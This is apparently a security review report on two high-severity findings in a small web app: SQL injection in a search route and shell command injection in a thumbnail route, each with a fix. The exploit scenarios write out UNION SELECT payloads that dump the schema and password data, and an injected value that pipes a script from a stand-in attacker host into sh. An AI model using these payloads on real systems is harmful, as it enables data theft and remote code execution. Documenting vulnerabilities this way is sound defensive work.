# Vuln 1: SQL Injection: `app.py:19`

* Severity: High
* Category: `sql_injection`
* Description: The new `/users/search` route reads `q` from the query string (line 18) and interpolates it with an f-string into `SELECT id, name FROM users WHERE name LIKE '%{term}%'`, which goes to sqlite3 `execute` with no parameter binding. The route requires no authentication.
* Exploit Scenario: `GET /users/search?q=' UNION SELECT name, sql FROM sqlite_master--` returns the database schema in the JSON `id`/`name` fields; `?q=' UNION SELECT id, password FROM users--` (or any other two columns from any table) then dumps arbitrary data. sqlite3 refuses stacked statements, so the impact is reading the entire database.
* Recommendation: Bind the value as a parameter: `db().execute("SELECT id, name FROM users WHERE name LIKE ?", (f"%{term}%",))`.

# Vuln 2: Command Injection: `thumbnails.py:10`

* Severity: High
* Category: `command_injection`
* Description: The `filename` form field (line 9) is placed twice into a command string run by `subprocess.run(..., shell=True)`, so shell metacharacters in it execute as commands with the web server's privileges. There is no validation or authentication. `thumbnails.py` is untracked and nothing imports it yet, so the route becomes live once the app is started through this module or the file is wired in.
* Exploit Scenario: `POST /thumbnails` with `filename=x; curl http://attacker/s | sh #` makes `/bin/sh` run the attacker's command after `convert`, giving remote code execution on the server.
* Recommendation: Drop `shell=True` and pass an argument list, `subprocess.run(["convert", f"uploads/{safe}", "-resize", "200x200", f"thumbs/{safe}"], check=True)`, where `safe` is `filename` reduced by `werkzeug.utils.secure_filename` or checked against an allowlist regex so it cannot contain path separators.
